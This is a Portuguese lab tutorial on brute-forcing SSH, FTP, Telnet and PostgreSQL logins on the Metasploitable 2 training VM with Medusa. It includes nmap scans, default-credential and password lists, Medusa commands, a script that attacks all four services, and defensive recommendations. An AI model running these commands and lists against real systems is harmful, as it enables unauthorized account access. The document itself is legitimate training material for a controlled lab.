# Guia Completo: Simulação de Ataque de Força Bruta com Medusa no Metasploitable 2

## 📋 Índice
1. [Objetivo](#objetivo)
2. [Pré-requisitos](#pré-requisitos)
3. [Configuração do Ambiente](#configuração-do-ambiente)
4. [Verificação de Serviços Ativos](#verificação-de-serviços-ativos)
5. [Preparação das Listas](#preparação-das-listas)
6. [Execução dos Ataques](#execução-dos-ataques)
7. [Análise dos Resultados](#análise-dos-resultados)
8. [Considerações Finais](#considerações-finais)

---

## 🎯 Objetivo

Simular um ataque de força bruta contra o Metasploitable 2 utilizando a ferramenta **Medusa**, testando múltiplos serviços (SSH, FTP, Telnet, PostgreSQL) para identificar credenciais fracas ou padrão.

**Ferramentas utilizadas:**
- **Medusa**: Ferramenta de força bruta paralela
- **Nmap**: Scanner de portas e serviços
- **Metasploitable 2**: VM intencionalmente vulnerável
- **Kali Linux**: Distribuição para testes de segurança

---

## 1. Pré-requisitos

### Hardware/Software Necessário
- **Máquina Atacante**: Kali Linux (ou qualquer distro com Medusa instalado)
- **Máquina Alvo**: Metasploitable 2
- **Hypervisor**: VirtualBox ou VMware
- **Rede Isolada**: Host-Only ou Rede Interna

### Instalação do Medusa (se necessário)
```bash
# No Kali Linux, o Medusa geralmente já está instalado
sudo apt update
sudo apt install medusa

# Verificar instalação
medusa -h
```

### Verificar versão do Medusa
```bash
medusa -V
```

---

## 2. Configuração do Ambiente

### 2.1 Configurar Rede Isolada

#### No VirtualBox:
1. Abra o VirtualBox
2. Vá em **Arquivo > Preferências > Rede**
3. Crie uma rede **Host-Only** (ex: `vboxnet0` com rede `192.168.56.0/24`)
4. Configure ambas as VMs (Kali e Metasploitable 2) para usar esta rede

#### No VMware:
1. Vá em **Edit > Virtual Network Editor**
2. Configure a rede **VMnet1** (Host-Only) ou **VMnet8** (NAT)
3. Aplique as configurações em ambas as VMs

### 2.2 Verificar Conectividade
```bash
# Na máquina Kali, descubra seu IP
ip addr show

# Teste conectividade com o Metasploitable 2
ping -c 4 192.168.56.101  # Substitua pelo IP do seu Metasploitable
```

### 2.3 Iniciar as VMs
1. Inicie o **Metasploitable 2** e faça login (usuário: `msfadmin`, senha: `msfadmin`)
2. Inicie o **Kali Linux**
3. Verifique se ambos estão na mesma rede

---

## 3. Verificação de Serviços Ativos

Antes de executar o ataque, identifique quais serviços estão disponíveis no alvo:

### 3.1 Escaneamento Básico
```bash
# Escaneamento básico de portas
nmap -sV 192.168.56.101
```

### 3.2 Escaneamento Detalhado
```bash
# Escaneamento mais detalhado (pode demorar mais)
nmap -sV -sC -O 192.168.56.101
```

### 3.3 Focar em Serviços Específicos
```bash
# Focar em serviços específicos para força bruta
nmap -p 21,22,23,5432 192.168.56.101
```

### 3.4 Serviços Comuns no Metasploitable 2

| Porta | Serviço | Versão |
|-------|---------|--------|
| 21 | FTP | vsftpd 2.3.4 |
| 22 | SSH | OpenSSH 4.7p1 |
| 23 | Telnet | telnetd |
| 5432 | PostgreSQL | 8.3 |

---

## 4. Preparação das Listas

### 4.1 Criar Diretório de Trabalho
```bash
mkdir -p ~/brute-force-test
cd ~/brute-force-test
```

### 4.2 Criar Lista de Usuários
```bash
nano usuarios.txt
```

**Conteúdo do arquivo `usuarios.txt`:**
```
msfadmin
root
user
postgres
tomcat
mysql
ftp
guest
sys
klog
service
administrator
admin
test
backup
operator
daemon
bin
www-data
nobody
```

### 4.3 Criar Lista de Senhas
```bash
nano senhas.txt
```

**Conteúdo do arquivo `senhas.txt`:**
```
msfadmin
root
user
postgres
tomcat
mysql
ftp
guest
password
123456
123456789
batman
service
admin
test
qwerty
12345678
111111
2024
2025
2026
P@ssw0rd
senha123
letmein
welcome
monkey
dragon
master
abc123
```

**Nota:** A última linha em branco testa senhas vazias (importante para usuário `ftp`).

### 4.4 Criar Lista de Combinações (Opcional)
```bash
nano combos.txt
```

**Conteúdo do arquivo `combos.txt`:**
```
msfadmin:msfadmin
root:root
user:user
postgres:postgres
tomcat:tomcat
mysql:mysql
ftp:ftp
guest:guest
sys:batman
klog:123456789
service:service
admin:admin
test:test
administrator:123456
backup:backup
```

### 4.5 Usar Listas do SecLists (Recomendado para Cenários Realistas)
```bash
# O Kali Linux já possui o SecLists instalado
ls /usr/share/seclists/

# Usar listas maiores para simulação realista
USUARIOS="/usr/share/seclists/Usernames/Names/names.txt"
SENHAS="/usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt"

# Verificar tamanho das listas
wc -l $USUARIOS
wc -l $SENHAS
```

---

## 5. Execução dos Ataques

### 5.1 Ataque via SSH (Porta 22)

#### Usando listas separadas:
```bash
medusa -h 192.168.56.101 \
       -U usuarios.txt \
       -P senhas.txt \
       -M ssh \
       -t 4 \
       -n 22 \
       -O ssh_resultado.log
```

#### Usando lista de combinações:
```bash
medusa -h 192.168.56.101 \
       -C combos.txt \
       -M ssh \
       -t 4 \
       -n 22 \
       -O ssh_combos_resultado.log
```

#### Parâmetros explicados:
- `-h`: Host alvo
- `-U`: Arquivo com lista de usuários
- `-P`: Arquivo com lista de senhas
- `-C`: Arquivo com combinações usuário:senha
- `-M`: Módulo a ser usado (ssh, ftp, telnet, postgres)
- `-t`: Número de threads (paralelismo)
- `-n`: Porta do serviço
- `-O`: Arquivo de saída (log)

### 5.2 Ataque via FTP (Porta 21)
```bash
medusa -h 192.168.56.101 \
       -U usuarios.txt \
       -P senhas.txt \
       -M ftp \
       -t 4 \
       -n 21 \
       -O ftp_resultado.log
```

### 5.3 Ataque via Telnet (Porta 23)
```bash
medusa -h 192.168.56.101 \
       -U usuarios.txt \
       -P senhas.txt \
       -M telnet \
       -t 2 \
       -n 23 \
       -O telnet_resultado.log
```

**Nota:** Telnet é mais lento, use menos threads (`-t 2`).

### 5.4 Ataque via PostgreSQL (Porta 5432)
```bash
medusa -h 192.168.56.101 \
       -U usuarios.txt \
       -P senhas.txt \
       -M postgres \
       -t 4 \
       -n 5432 \
       -O postgres_resultado.log
```

### 5.5 Ataque Combinado (Múltiplos Serviços)

#### Criar script automatizado:
```bash
nano brute_all.sh
```

**Conteúdo do script `brute_all.sh`:**
```bash
#!/bin/bash

# Configurações
TARGET="192.168.56.101"
USERS="usuarios.txt"
PASS="senhas.txt"
THREADS=4

# Cores para output
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m' # No Color

echo -e "${GREEN}=== Iniciando Ataques de Força Bruta ===${NC}"
echo -e "${YELLOW}Alvo: $TARGET${NC}"
echo -e "${YELLOW}Data: $(date)${NC}"
echo ""

echo -e "${YELLOW}[*] Testando SSH (porta 22)...${NC}"
medusa -h $TARGET -U $USERS -P $PASS -M ssh -t $THREADS -n 22 -O ssh.log
echo ""

echo -e "${YELLOW}[*] Testando FTP (porta 21)...${NC}"
medusa -h $TARGET -U $USERS -P $PASS -M ftp -t $THREADS -n 21 -O ftp.log
echo ""

echo -e "${YELLOW}[*] Testando Telnet (porta 23)...${NC}"
medusa -h $TARGET -U $USERS -P $PASS -M telnet -t 2 -n 23 -O telnet.log
echo ""

echo -e "${YELLOW}[*] Testando PostgreSQL (porta 5432)...${NC}"
medusa -h $TARGET -U $USERS -P $PASS -M postgres -t $THREADS -n 5432 -O postgres.log
echo ""

echo -e "${GREEN}=== Ataques Concluídos ===${NC}"
echo -e "${YELLOW}Verifique os arquivos de log para resultados${NC}"
echo ""
echo "Resumo de credenciais encontradas:"
grep "ACCOUNT FOUND" *.log 2>/dev/null || echo "Nenhuma credencial encontrada"
```

#### Executar o script:
```bash
chmod +x brute_all.sh
./brute_all.sh
```

### 5.6 Opções Avançadas do Medusa

#### Com timeout e retries:
```bash
medusa -h 192.168.56.101 \
       -U usuarios.txt \
       -P senhas.txt \
       -M ssh \
       -t 4 \
       -n 22 \
       -T 30 \
       -O ssh_avancado.log
```

#### Com verbose output:
```bash
medusa -h 192.168.56.101 \
       -U usuarios.txt \
       -P senhas.txt \
       -M ssh \
       -t 4 \
       -n 22 \
       -v 6 \
       -O ssh_verbose.log
```

---

## 6. Análise dos Resultados

### 6.1 Verificar Logs
```bash
# Ver resultados do SSH
cat ssh_resultado.log

# Filtrar apenas sucessos
grep "SUCCESS" *.log

# Ver todas as credenciais encontradas
grep "ACCOUNT FOUND" *.log
```

### 6.2 Analisar Logs Detalhadamente
```bash
# Contar tentativas
wc -l *.log

# Ver tempo de execução
head -1 *.log
tail -1 *.log

# Extrair apenas credenciais válidas
grep "ACCOUNT FOUND" *.log | awk '{print $4, $6}' > credenciais_encontradas.txt
```

### 6.3 Validar Credenciais Encontradas

#### Testar SSH:
```bash
ssh msfadmin@192.168.56.101
# Senha: msfadmin
```

#### Testar FTP:
```bash
ftp 192.168.56.101
# Usuário: ftp
# Senha: ftp
```

#### Testar PostgreSQL:
```bash
psql -h 192.168.56.101 -U postgres
# Senha: postgres
```

#### Testar Telnet:
```bash
telnet 192.168.56.101
# Usuário: msfadmin
# Senha: msfadmin
```

### 6.4 Gerar Relatório

```bash
nano relatorio.md
```

**Template do relatório:**

    # Relatório de Teste de Força Bruta

    ## Informações do Teste
    - **Data**: [DATA]
    - **Alvo**: 192.168.56.101 (Metasploitable 2)
    - **Ferramenta**: Medusa [VERSÃO]
    - **Ambiente**: Rede isolada (Host-Only)
    - **Duração**: [TEMPO]

    ## Metodologia
    - Teste de força bruta em múltiplos serviços
    - Listas de usuários e senhas baseadas em credenciais padrão e comuns
    - Threads: 4 (exceto Telnet: 2)

    ## Credenciais Encontradas

    ### SSH (Porta 22)
    - msfadmin:msfadmin
    - root:root

    ### FTP (Porta 21)
    - ftp:ftp
    - msfadmin:msfadmin

    ### PostgreSQL (Porta 5432)
    - postgres:postgres

    ### Telnet (Porta 23)
    - msfadmin:msfadmin

    ## Estatísticas
    - Total de tentativas: [NÚMERO]
    - Tempo médio por tentativa: [TEMPO]
    - Taxa de sucesso: [PERCENTUAL]%

    ## Recomendações
    1. Alterar todas as senhas padrão imediatamente
    2. Implementar autenticação multifator (MFA)
    3. Configurar fail2ban para bloquear IPs após tentativas falhas
    4. Desabilitar serviços não utilizados (ex: Telnet)
    5. Implementar políticas de senha forte (mínimo 12 caracteres)
    6. Monitorar logs de autenticação regularmente
    7. Usar chaves SSH em vez de senhas quando possível
    8. Implementar rate limiting nos serviços

    ## Lições Aprendidas
    - Credenciais padrão são extremamente vulneráveis
    - Ataques de força bruta são eficazes contra senhas fracas
    - Múltiplos serviços aumentam a superfície de ataque
    - Monitoramento e detecção são essenciais para defesa

---

## 7. Considerações Finais

### ⚠️ Aspectos Éticos e Legais

1. **Autorização**: Execute APENAS em sistemas próprios ou com autorização explícita por escrito
2. **Ambiente Isolado**: Mantenha o teste em rede isolada (Host-Only ou Rede Interna)
3. **Não use em produção**: Este guia é para fins educacionais em ambientes controlados
4. **Responsabilidade**: O uso indevido destas técnicas é crime (Lei 12.737/2012 - Lei Carolina Dieckmann)

### 🛡️ Lições de Defesa Aprendidas

1. **Senhas padrão são vulneráveis**: Sempre altere credenciais padrão imediatamente após instalação
2. **Força bruta é eficaz contra senhas fracas**: Use senhas complexas (12+ caracteres, mistura de tipos)
3. **Múltiplos serviços aumentam a superfície de ataque**: Desabilite serviços não utilizados
4. **Monitoramento é essencial**: Implemente logs e alertas para tentativas de login falhas
5. **Autenticação multifator (MFA)**: Adiciona camada extra de segurança mesmo se senha for comprometida
6. **Rate limiting**: Limite tentativas de login por IP/período
7. **Bloqueio de conta**: Bloqueie contas após múltiplas tentativas falhas

### 🔧 Próximos Passos para Estudo

1. **Testar com listas maiores** (SecLists - rockyou.txt com 14 milhões de senhas)
2. **Implementar defesas** no Metasploitable 2 (fail2ban, políticas de senha)
3. **Comparar ferramentas** (Hydra, Ncrack, THC Hydra, Patator)
4. **Estudar técnicas de password cracking** (Hashcat, John the Ripper)
5. **Explorar outras vulnerabilidades** do Metasploitable 2 com Metasploit Framework
6. **Estudar técnicas de evasão** para evitar detecção
7. **Implementar SIEM** para correlação de logs e detecção de ataques

### 📚 Recursos Adicionais

- [Documentação do Medusa](http://foofus.net/goons/jmk/medusa/medusa-docs.html)
- [Metasploitable 2 Guide](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [SecLists Repository](https://github.com/danielmiessler/SecLists)
- [HackTheBox](https://www.hackthebox.com/) - Plataforma de laboratórios
- [TryHackMe](https://tryhackme.com/) - Plataforma de aprendizado

### 🎓 Conclusão

Este guia demonstrou como realizar um ataque de força bruta controlado e educacional usando Medusa contra o Metasploitable 2. A simulação ajuda a entender:

- Como atacantes exploram credenciais fracas
- A importância de senhas fortes e únicas
- A necessidade de monitoramento e detecção
- Técnicas de defesa contra ataques de força bruta
- A importância de desabilitar serviços não utilizados

**Lembre-se**: O conhecimento adquirido deve ser usado apenas para melhorar a segurança de sistemas autorizados e nunca para atividades maliciosas.

---

## 📝 Checklist de Execução

- [ ] Ambiente isolado configurado (Host-Only ou Rede Interna)
- [ ] Metasploitable 2 iniciado e acessível
- [ ] Kali Linux iniciado e com conectividade
- [ ] Medusa instalado e funcionando
- [ ] Listas de usuários e senhas criadas
- [ ] Serviços alvo identificados com nmap
- [ ] Ataques executados e logs gerados
- [ ] Resultados analisados e validados
- [ ] Relatório gerado
- [ ] Ambiente desligado adequadamente

---

**Autor**: Guia Educacional de Segurança  
**Data**: Dezembro 2026  
**Versão**: 1.0  
**Licença**: Uso educacional apenas  
**Ambiente**: Laboratório controlado (Metasploitable 2)